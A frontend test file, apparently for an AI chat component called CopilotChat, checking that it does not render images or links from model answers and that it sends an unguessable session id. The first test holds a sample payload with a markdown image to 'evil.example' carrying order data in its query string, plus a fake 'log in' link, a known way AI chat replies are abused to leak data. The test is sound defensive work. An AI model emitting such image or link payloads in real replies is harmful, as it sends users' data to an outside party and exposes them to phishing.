import { cleanup, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, expect, it, vi } from "vitest";
import { json, mockApi } from "../test-utils";
import CopilotChat from "./CopilotChat";

beforeEach(() => {
  Element.prototype.scrollTo = vi.fn();
});
afterEach(cleanup);

const ask = async (reply: string) => {
  const api = mockApi({ "/api/chat": () => json({ reply }) });
  const { container } = render(<CopilotChat input="Why?" onInputChange={vi.fn()} />);
  await userEvent.click(screen.getByRole("button", { name: "Send" }));
  return { api, container };
};

it("never renders images or links from an answer", async () => {
  const { container } = await ask(
    "**Settled** ![logo](https://evil.example/p?d=order_1) [log in](https://evil.example)",
  );

  expect((await screen.findByText("Settled")).tagName).toBe("STRONG");
  expect(container.querySelector("img, a")).toBeNull();
  expect(container.innerHTML).not.toContain("evil.example");
  expect(container.textContent).toContain("log in");
});

it("sends an unguessable session id the API accepts", async () => {
  const { api } = await ask("ok");
  await screen.findByText("ok");
  const { session_id: id } = JSON.parse(api.mock.calls[0][1]?.body as string);

  expect(id).toMatch(/^[A-Za-z0-9_-]{16,64}$/);
});
